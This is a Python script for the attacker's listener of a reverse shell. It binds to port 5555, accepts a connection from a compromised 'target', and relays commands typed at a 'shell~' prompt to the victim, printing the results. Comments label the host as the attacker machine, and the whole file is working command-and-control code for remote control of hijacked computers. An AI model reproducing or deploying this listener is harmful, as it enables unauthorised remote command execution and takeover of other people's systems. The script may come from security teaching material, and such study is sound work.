import json
import socket

def reliable_send(data):
    jsondata = json.dumps(data)
    target.send(jsondata.encode())

def reliable_recv():
    data = ''
    while True:
        try:
            data = data + target.recv(1024).decode().rstrip()
            return json.loads(data)
        except ValueError:
            continue

def target_communication():
    while True:
        command = input('* shell~%s: ' % str(ip))
        reliable_send(command)
        if command == 'quit':
            break
        elif command[:3] == 'cd ':
            pass
        else:
            result = reliable_recv()
            print(result)

#socket.AF_INET == tells that we are making connection over ipv4
#socket.SOCK_STREAM == tells that we will be using tcp connection
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

# sock.bind(('IP_OF_HOST/Attacker_MACHINE', port on which we will listen ))
sock.bind(('', 5555))

print('[+] Listening for the incoming connections')

sock.listen(5)

# accepting incoming connection and storing ip add in ip variable
target, ip = sock.accept()

print('[+] Target Connected From:  ' + str(ip))

target_communication()